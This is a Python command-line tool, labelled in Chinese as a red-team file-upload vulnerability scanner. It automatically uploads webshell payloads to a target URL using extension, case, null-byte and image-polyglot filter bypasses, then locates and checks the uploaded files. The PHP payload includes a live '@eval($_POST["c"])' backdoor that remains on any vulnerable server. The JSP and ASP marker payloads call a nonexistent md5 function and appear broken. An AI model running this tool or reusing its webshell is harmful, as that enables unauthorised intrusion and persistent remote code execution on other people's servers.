#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
红队文件上传漏洞探测工具
用于自动探测文件上传接口的高危缺陷
"""

import requests
import re
import os
import time
import argparse
from urllib.parse import urljoin, urlparse

# 禁用SSL警告
requests.packages.urllib3.disable_warnings()

class UploadScanner:
    def __init__(self, target_url, upload_param='file', proxy=None, timeout=10, verify_ssl=False):
        self.target_url = target_url
        self.upload_param = upload_param
        self.timeout = timeout
        self.verify_ssl = verify_ssl
        self.proxies = {'http': proxy, 'https': proxy} if proxy else None
        self.session = requests.Session()
        self.results = []
        
    def generate_payloads(self):
        """生成各种绕过载荷"""
        payloads = []
        
        # Webshell 内容
        php_shell = '<?php echo md5("uploaded"); @eval($_POST["c"]);?>'
        jsp_shell = '<% out.println(md5("uploaded")); %>'
        asp_shell = '<%=md5("uploaded")%>'
        
        # 基础危险扩展名
        dangerous_exts = [
            ('php', php_shell, 'application/x-php'),
            ('php5', php_shell, 'application/x-php'),
            ('php4', php_shell, 'application/x-php'),
            ('php3', php_shell, 'application/x-php'),
            ('phtml', php_shell, 'application/x-php'),
            ('jsp', jsp_shell, 'application/x-jsp'),
            ('jspx', jsp_shell, 'application/x-jsp'),
            ('asp', asp_shell, 'application/x-asp'),
            ('aspx', asp_shell, 'application/x-aspx'),
            ('cer', asp_shell, 'application/x-asp'),
            ('asa', asp_shell, 'application/x-asp'),
        ]
        
        # 双扩展名绕过
        dual_exts = [
            ('php.jpg', php_shell, 'image/jpeg'),
            ('php.png', php_shell, 'image/png'),
            ('php.gif', php_shell, 'image/gif'),
            ('php.jpeg', php_shell, 'image/jpeg'),
            ('php.webp', php_shell, 'image/webp'),
            ('jsp.jpg', jsp_shell, 'image/jpeg'),
            ('asp.jpg', asp_shell, 'image/jpeg'),
        ]
        
        # 大小写绕过
        case_exts = [
            ('Php', php_shell, 'application/x-php'),
            ('PHP', php_shell, 'application/x-php'),
            ('pHp', php_shell, 'application/x-php'),
            ('phP', php_shell, 'application/x-php'),
        ]
        
        # 空格绕过
        space_exts = [
            ('php ', php_shell, 'application/x-php'),
            ('php .jpg', php_shell, 'image/jpeg'),
        ]
        
        # 点绕过
        dot_exts = [
            ('php.', php_shell, 'application/x-php'),
            ('php.jpg.', php_shell, 'image/jpeg'),
        ]
        
        # 特殊字符绕过
        special_exts = [
            ('php%00.jpg', php_shell, 'image/jpeg'),
            ('php\x00.jpg', php_shell, 'image/jpeg'),
        ]
        
        # 组合所有基础载荷
        for name, content, mime in dangerous_exts:
            payloads.append({
                'name': f'payload.{name}',
                'content': content.encode(),
                'mime': mime,
                'ext': name,
                'type': 'dangerous_ext'
            })
        
        for name, content, mime in dual_exts:
            payloads.append({
                'name': f'payload.{name}',
                'content': content.encode(),
                'mime': mime,
                'ext': name,
                'type': 'dual_ext'
            })
        
        for name, content, mime in case_exts:
            payloads.append({
                'name': f'payload.{name}',
                'content': content.encode(),
                'mime': mime,
                'ext': name,
                'type': 'case_bypass'
            })
        
        for name, content, mime in space_exts:
            payloads.append({
                'name': f'payload.{name}',
                'content': content.encode(),
                'mime': mime,
                'ext': name,
                'type': 'space_bypass'
            })
        
        for name, content, mime in dot_exts:
            payloads.append({
                'name': f'payload.{name}',
                'content': content.encode(),
                'mime': mime,
                'ext': name,
                'type': 'dot_bypass'
            })
        
        for name, content, mime in special_exts:
            try:
                decoded_name = name.encode().decode('unicode_escape')
                payloads.append({
                    'name': f'payload.{decoded_name}',
                    'content': content.encode(),
                    'mime': mime,
                    'ext': decoded_name,
                    'type': 'special_char_bypass'
                })
            except:
                pass
        
        # 图片马载荷
        # GIF89a 头
        gif_magic = b'GIF89a\x01\x00\x01\x00\x80\x01\x00\x00\x00\x00\xff\xff\xff'
        # JPG 头
        jpg_magic = b'\xff\xd8\xff\xe0\x00\x10JFIF'
        # PNG 头
        png_magic = b'\x89PNG\r\n\x1a\n'
        
        # GIF 图片马
        payloads.append({
            'name': 'shell.gif',
            'content': gif_magic + b'\n' + php_shell.encode(),
            'mime': 'image/gif',
            'ext': 'gif',
            'type': 'image_shell_gif'
        })
        
        payloads.append({
            'name': 'shell.php.gif',
            'content': gif_magic + b'\n' + php_shell.encode(),
            'mime': 'image/gif',
            'ext': 'php.gif',
            'type': 'image_shell_gif_dual'
        })
        
        # JPG 图片马
        payloads.append({
            'name': 'shell.jpg',
            'content': jpg_magic + b'\n' + php_shell.encode(),
            'mime': 'image/jpeg',
            'ext': 'jpg',
            'type': 'image_shell_jpg'
        })
        
        payloads.append({
            'name': 'shell.php.jpg',
            'content': jpg_magic + b'\n' + php_shell.encode(),
            'mime': 'image/jpeg',
            'ext': 'php.jpg',
            'type': 'image_shell_jpg_dual'
        })
        
        # PNG 图片马
        payloads.append({
            'name': 'shell.png',
            'content': png_magic + b'\n' + php_shell.encode(),
            'mime': 'image/png',
            'ext': 'png',
            'type': 'image_shell_png'
        })
        
        payloads.append({
            'name': 'shell.php.png',
            'content': png_magic + b'\n' + php_shell.encode(),
            'mime': 'image/png',
            'ext': 'php.png',
            'type': 'image_shell_png_dual'
        })
        
        return payloads
    
    def try_upload(self, payload):
        """尝试上传单个载荷"""
        try:
            files = {
                self.upload_param: (payload['name'], payload['content'], payload['mime'])
            }
            
            # 添加一些额外字段，模拟真实表单
            data = {
                'submit': 'upload'
            }
            
            response = self.session.post(
                self.target_url,
                files=files,
                data=data,
                timeout=self.timeout,
                verify=self.verify_ssl,
                proxies=self.proxies,
                allow_redirects=True
            )
            
            return {
                'success': True,
                'response': response,
                'payload': payload
            }
        except Exception as e:
            return {
                'success': False,
                'error': str(e),
                'payload': payload
            }
    
    def extract_upload_path(self, response, payload_name):
        """从响应中提取上传路径"""
        paths = []
        
        # 尝试从响应文本中提取路径
        text = response.text
        
        # 常见的上传路径模式
        patterns = [
            r'(?:src|href|url)[\"\']([^\"\']*?(?:upload|files|img|image)[^\"\']*?)[\"\']',
            r'([a-zA-Z0-9_\-/.]*?/[a-zA-Z0-9_\-]*\.(?:php|php5|jsp|asp|aspx|gif|jpg|jpeg|png))',
            r'(?:文件|file)[^\n]*?([a-zA-Z0-9_\-/.]+\.[a-zA-Z0-9]+)',
            r'(?:路径|path)[^\n]*?([a-zA-Z0-9_\-/.]+\.[a-zA-Z0-9]+)',
        ]
        
        for pattern in patterns:
            matches = re.findall(pattern, text, re.IGNORECASE)
            for match in matches:
                # 排除一些明显不是路径的内容
                if not any(x in match.lower() for x in ['javascript:', 'mailto:', '#', 'http://', 'https://']):
                    paths.append(match)
        
        # 尝试基于文件名构建可能的路径
        common_dirs = [
            'upload', 'uploads', 'uploaded', 'files', 'images', 'img',
            'tmp', 'temp', 'cache', 'static', 'public', 'assets'
        ]
        
        for directory in common_dirs:
            paths.append(f'{directory}/{payload_name}')
            paths.append(f'{directory}/{payload_name}')
        
        # 去重
        paths = list(set(paths))
        
        return paths
    
    def verify_execution(self, base_url, possible_paths):
        """验证文件是否被解析执行"""
        success_paths = []
        
        for path in possible_paths:
            try:
                # 构建完整URL
                if path.startswith('http'):
                    full_url = path
                else:
                    if path.startswith('/'):
                        # 绝对路径，相对于域名
                        parsed = urlparse(base_url)
                        full_url = f'{parsed.scheme}://{parsed.netloc}{path}'
                    else:
                        # 相对路径
                        full_url = urljoin(base_url, path)
                
                # 访问文件
                response = self.session.get(
                    full_url,
                    timeout=self.timeout,
                    verify=self.verify_ssl,
                    proxies=self.proxies
                )
                
                # 检查是否包含我们的标记 md5('uploaded') = '1a79a4d60de6718e8e5b326e338ae533'
                check_md5 = '1a79a4d60de6718e8e5b326e338ae533'
                if check_md5 in response.text or check_md5.lower() in response.text.lower():
                    success_paths.append({
                        'url': full_url,
                        'status_code': response.status_code,
                        'response_preview': response.text[:200] if len(response.text) > 200 else response.text
                    })
                
            except Exception as e:
                continue
        
        return success_paths
    
    def scan(self):
        """执行完整的扫描流程"""
        print(f"[*] 开始扫描目标: {self.target_url}")
        print(f"[*] 生成攻击载荷...")
        
        payloads = self.generate_payloads()
        print(f"[*] 共生成 {len(payloads)} 个攻击载荷")
        
        total = len(payloads)
        success_count = 0
        
        for i, payload in enumerate(payloads, 1):
            print(f"[*] 正在测试 ({i}/{total}): {payload['name']} ({payload['type']})")
            
            # 尝试上传
            result = self.try_upload(payload)
            
            if not result['success']:
                print(f"[-] 上传失败: {result['error']}")
                continue
            
            response = result['response']
            print(f"[+] 上传请求完成，状态码: {response.status_code}")
            
            # 检查上传是否可能成功
            # 状态码 200, 201, 302 等可能表示成功
            if response.status_code not in [400, 403, 404, 405, 500, 503]:
                # 尝试提取上传路径
                possible_paths = self.extract_upload_path(response, payload['name'])
                
                if possible_paths:
                    print(f"[*] 发现可能的上传路径: {possible_paths[:5]}")
                    
                    # 验证执行
                    exec_results = self.verify_execution(self.target_url, possible_paths)
                    
                    if exec_results:
                        for exec_result in exec_results:
                            print(f"\n[!] ========== 发现高危漏洞! ==========")
                            print(f"[!] 载荷类型: {payload['type']}")
                            print(f"[!] 文件名: {payload['name']}")
                            print(f"[!] 访问URL: {exec_result['url']}")
                            print(f"[!] 状态码: {exec_result['status_code']}")
                            print(f"[!] 响应预览: {exec_result['response_preview']}")
                            print(f"[!] ====================================\n")
                            
                            success_count += 1
                            self.results.append({
                                'type': payload['type'],
                                'filename': payload['name'],
                                'url': exec_result['url'],
                                'status': 'VULNERABLE'
                            })
                else:
                    print(f"[-] 未能从响应中提取上传路径")
            else:
                print(f"[-] 上传可能被拒绝，状态码: {response.status_code}")
            
            # 稍微延迟，避免过于频繁请求
            time.sleep(0.3)
        
        # 扫描完成
        print(f"\n[*] 扫描完成!")
        print(f"[*] 共发现 {success_count} 个可利用的上传漏洞")
        
        if self.results:
            print("\n[!] 漏洞列表:")
            for i, result in enumerate(self.results, 1):
                print(f"  {i}. [{result['type']}] {result['filename']} -> {result['url']}")
        
        return self.results


def main():
    parser = argparse.ArgumentParser(description='红队文件上传漏洞探测工具')
    parser.add_argument('-u', '--url', required=True, help='目标上传接口URL')
    parser.add_argument('-p', '--param', default='file', help='上传参数名 (默认: file)')
    parser.add_argument('--proxy', help='代理地址 (如: http://127.0.0.1:8080)')
    parser.add_argument('--timeout', type=int, default=10, help='请求超时时间 (默认: 10秒)')
    parser.add_argument('--ssl-verify', action='store_true', help='验证SSL证书 (默认: False)')
    
    args = parser.parse_args()
    
    scanner = UploadScanner(
        target_url=args.url,
        upload_param=args.param,
        proxy=args.proxy,
        timeout=args.timeout,
        verify_ssl=args.ssl_verify
    )
    
    scanner.scan()


if __name__ == '__main__':
    main()
